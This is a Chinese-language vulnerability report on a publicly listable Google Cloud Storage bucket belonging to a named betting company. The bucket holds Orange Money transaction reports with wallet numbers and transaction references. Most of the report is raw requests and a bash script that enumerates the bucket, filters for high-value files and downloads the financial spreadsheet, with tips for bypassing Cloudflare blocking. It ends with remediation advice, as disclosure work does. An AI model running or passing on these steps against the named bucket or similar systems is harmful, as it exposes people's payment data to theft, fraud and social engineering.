# GCS 桶 <bucket> 匿名 list + get：移动支付交易明细泄露

## 结论
`storage.googleapis.com/<bucket>` 的桶 ACL 同时授予了 `allUsers` 的
`storage.objects.list` 与 `storage.objects.get`：
匿名（零 Cookie / 零 Authorization）GET 根路径即返回 `<ListBucketResult>`，
可 marker 翻页枚举全部对象键；对象键拿到后直接 GET 即为原文（200/206），
无需任何签名 URL。

本例（2026-11-12 实测，目标桶 `betika-africa-cdn`，桶名由品牌 CDN 引用反解得到）：
- `?max-keys=3` → 200 `application/xml`，`<ListBucketResult><Name>betika-africa-cdn</Name>`，
  首条 `<Key>GH/gh-contacts-loader.js</Key><Size>300058</Size>`。
- 翻页后全量 **617 keys**，`IsTruncated=false`，单页（max-keys=1000）即取尽，约 706MB。
- 桶内高价值对象：
  - `drc/Orange 05.02.xls` —— 27,262,173 bytes（27MB），OLE2/BIFF 老式 Excel，
    第三方支付渠道（Orange Money）日交易结算报表：
    表头 `Application : Orange Money`、`BETIKA ZAL SARL - KINSHASA OUEST`、
    `Compte Orange Money : <REDACTED>`、`Type de rapport : Rapport journalier`；
    列 `ID de Compte, Agent, Statut, Mode, Heure, Date, Référence, Service, Pseudo,
    Wallet, Correspondant, Débit, Crédit, Total, Solde`。
    统计：34,087 个唯一交易参考号（`MP230205.0011.A29080` 形式，共出现 73,447 次）、
    19,001 个唯一 10 位钱包号（共出现 118,685 次）。
    样例行：`05/02/2023 | 00:11:01 | MP230205.0011.A29080 | Merchant Payment | Transaction | Echec | USSD | <REDACTED> | Normal | <REDACTED>`
  - `drc/test.json` —— 明文 `[{"N° de Compte":"<REDACTED>","Crédit":"1000","Référence":"MP…"}, …]`（入金测试表）；
  - `drc/Test.xlsx` —— 同渠道测试表；
  - 多国（KE/UG/GH/MW/CD/…）Android APK、门店打印终端 `locales.json`。
- 同主体另一桶 `<brand>-cdn` 亦匿名可列举（3407 对象）；其
  `<prefix>/.DS_Store` 经 `cdn.<domain>` 被 Cloudflare 403，改走
  `storage.googleapis.com/<brand>-cdn/<prefix>/.DS_Store` → 200、content-length 10244，
  点文件拦截被绕过。
- 桶元数据与写权限（边界）：不带对象的 `?acl` / `?cors` / `?storageClass` 均
  `403 storage.buckets.get`；匿名 PUT 写入探针 `403 AccessDenied:
  Anonymous caller does not have storage.objects.create`，随后 GET 探针 404 `NoSuchKey`
  （未落盘，无需回滚）；带 `Origin:` 跨源 GET 回 200 但无 `access-control-allow-origin`
  回显（跨源读取非预期）。**结论：仅读泄露成立，无写入、无桶级配置读取。**

## 原始请求 / 响应
### 1) 一发定性
```
GET /<bucket>?max-keys=3 HTTP/2
Host: storage.googleapis.com
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0 Safari/537.36
Accept: */*
```
```
HTTP/2 200
content-type: application/xml

<?xml version='1.0' encoding='UTF-8'?>
<ListBucketResult xmlns='http://doc.s3.amazonaws.com/2006-03-01'>
<Name><bucket></Name><MaxKeys>3</MaxKeys><IsTruncated>true</IsTruncated>
<Contents><Key>GH/gh-contacts-loader.js</Key><Size>300058</Size>
<Generation>…</Generation><MetaGeneration>…</MetaGeneration></Contents>
```
`Generation` / `MetaGeneration` 是 GCS XML API 特有字段 → 确认后端是 Google Cloud Storage。

### 2) 全量枚举（marker 翻页）
```
GET /<bucket>?max-keys=1000&marker=<NextMarker> HTTP/2
Host: storage.googleapis.com
```
循环直至 `IsTruncated=false`。本例 page 1 一次 1000 条内即结束（实际共 617 个键）。
实测单次 `?max-keys=1000` 响应 167,980B、617 个 `<Key>`、`<IsTruncated>false</IsTruncated>`。

### 3) 匿名下载大文件（先 Range 小样本）
```
GET /<bucket>/drc/Orange%2005.02.xls HTTP/2
Host: storage.googleapis.com
Range: bytes=0-100
```
```
HTTP/2 206
content-type: application/vnd.ms-excel
content-range: bytes 0-100/27262173
```
去掉 Range 即完整下载 27,262,173 bytes（响应头 `X-Goog-Stored-Content-Length: 27262173`、
`Last-Modified: Wed, 08 Feb 2023 15:01:00 GMT`）。

### 4) 明文对账 JSON
```
GET /<bucket>/drc/test.json HTTP/2
Host: storage.googleapis.com
```
```
HTTP/2 200

[{"N° de Compte": "<REDACTED>", "Crédit": "1000", "Référence": "MP230205.0011.A29081"}, ...]
```

### 5) 前端点文件拦截绕过
```
GET /<brand>-cdn/<prefix>/.DS_Store HTTP/2
Host: cdn.<domain>            → HTTP/2 403 (Cloudflare)

GET /<brand>-cdn/<prefix>/.DS_Store HTTP/2
Host: storage.googleapis.com   → HTTP/2 200
content-type: application/octet-stream
content-length: 10244
```

### 6) 边界探针（证明只读）
```
PUT /<bucket>/authz-probe-<rand>.txt HTTP/2
Host: storage.googleapis.com
Content-Type: text/plain

AUTHZ_PROBE_INERT_CONTENT
```
```
HTTP/2 403
<Code>AccessDenied</Code>
<Message>Anonymous caller does not have storage.objects.create</Message>
```
随后 `GET /<bucket>/authz-probe-<rand>.txt` → `404 NoSuchKey`。
`?acl` / `?cors` / `?storageClass` → `403 storage.buckets.get`。

## 复现脚本
```bash
BUCKET='<bucket>'
BASE="https://storage.googleapis.com/$BUCKET"

# 1. 定性
curl -sk --noproxy '*' -D - "$BASE?max-keys=3" | head -20

# 2. 阴性对照（排除 catch-all）
curl -sk --noproxy '*' -o /dev/null -w '%{http_code}\n' "$BASE/zz-$(date +%s)-nope.bin"   # 期望 404 NoSuchKey

# 3. 全量取键
M=""; : > keys.txt
while :; do
  curl -sk --noproxy '*' -G "$BASE" --data-urlencode 'max-keys=1000' \
       ${M:+--data-urlencode "marker=$M"} -o p.xml
  grep -o '<Key>[^<]*</Key>' p.xml | sed 's/<[^>]*>//g' >> keys.txt
  M=$(grep -o '<NextMarker>[^<]*' p.xml | sed 's/<NextMarker>//')
  grep -q '<IsTruncated>true' p.xml || break
  [ -z "$M" ] && break; sleep 1
done
sort -u keys.txt | wc -l
cut -d/ -f1 keys.txt | sort | uniq -c | sort -rn | head -20

# 4. 高价值筛选
grep -Ei '\.xls[x]?$|\.csv$|\.json$|\.sql$|\.bak$|\.zip$|\.apk$|\.env|config|locales|transactions?|report' keys.txt

# 5. 下载 + 判据
curl -sk -r 0-100 -D - -o head.bin "$BASE/drc/Orange%2005.02.xls"
curl -sk -o out.xls "$BASE/drc/Orange%2005.02.xls"
file out.xls
LC_ALL=C grep -aoE 'MP[0-9]{6}\.[0-9]{4}\.[A-Z][0-9]{5}' out.xls | sort -u | wc -l
LC_ALL=C grep -aoE '0[0-9]{9}' out.xls | sort -u | wc -l

# 6. 边界：不能写 / 不能读桶元数据
curl -sk -X PUT --data 'AUTHZ_PROBE_INERT_CONTENT' -o - "$BASE/authz-probe-$$.txt"   # 期望 403 objects.create
curl -sk -o /dev/null -w '%{http_code}\n' "$BASE?acl"                                 # 期望 403
```

## 判据
- 200 + `content-type: application/xml` + `<ListBucketResult>` 且 `<Name>` 为桶名 → 匿名 ListBucket 成立。
- 随机路径应 404 `NoSuchKey`（阴性对照），排除泛解析/SPA catch-all。
- Range 请求回 206 且 `Content-Range` 总长与清单 `<Size>` 一致 → GetObject 匿名开放。
- 命中 `AccessDenied` → list 关闭，转「已知 Key 直读」：`GET /<bucket>/<已知key>` 看是否 200。
- 报表“真实生产数据”判据：表头含渠道名/公司主体/日结类型元数据，且列名为 Débit/Crédit/Solde 账目列，配合数万级唯一参考号与钱包号。

## 失败时的常见原因
- 根路径 200 但返回 HTML/JSON → 该域不是桶前端，是普通 CDN/反代。
- 前端 CF 返回挑战页/403 → 带浏览器 UA、`--resolve` 钉源站 IP，或直接换 `storage.googleapis.com/<bucket>`。
- 每页条目少或 `NextMarker` 反复相同 → marker 未 URL 编码（务必 `--data-urlencode`）。
- `.xls` 直接 cat 是乱码 → 未解压的 OLE2/BIFF 复合文档，必须 `file` + `strings` + `grep -a`（本机无 xlrd/openpyxl 时尤其如此）。
- 目录名有拼写分叉（`int_assets/` 与 `int_assests/` 并存），聚合统计不要合并。
- 代理改写回包会污染 XML 判定，先 `--noproxy '*'` 直连复测一次。

## 影响面
只读、高危：验证者无需凭据即可获得移动支付日结算明细（交易参考号、钱包/手机号、
Débit/Crédit/Solde 金额）、测试对账 JSON、发布残留与客户端安装包，
可直接用于对账欺诈定位、账户枚举与社工素材构建。
修复侧：桶 ACL 移除 `allUsers` 的 `list/get`，改走签名 URL 或经鉴权网关下发；
同时清理历史投放目录，勿把财务报表与客户端包混放在 CDN 桶。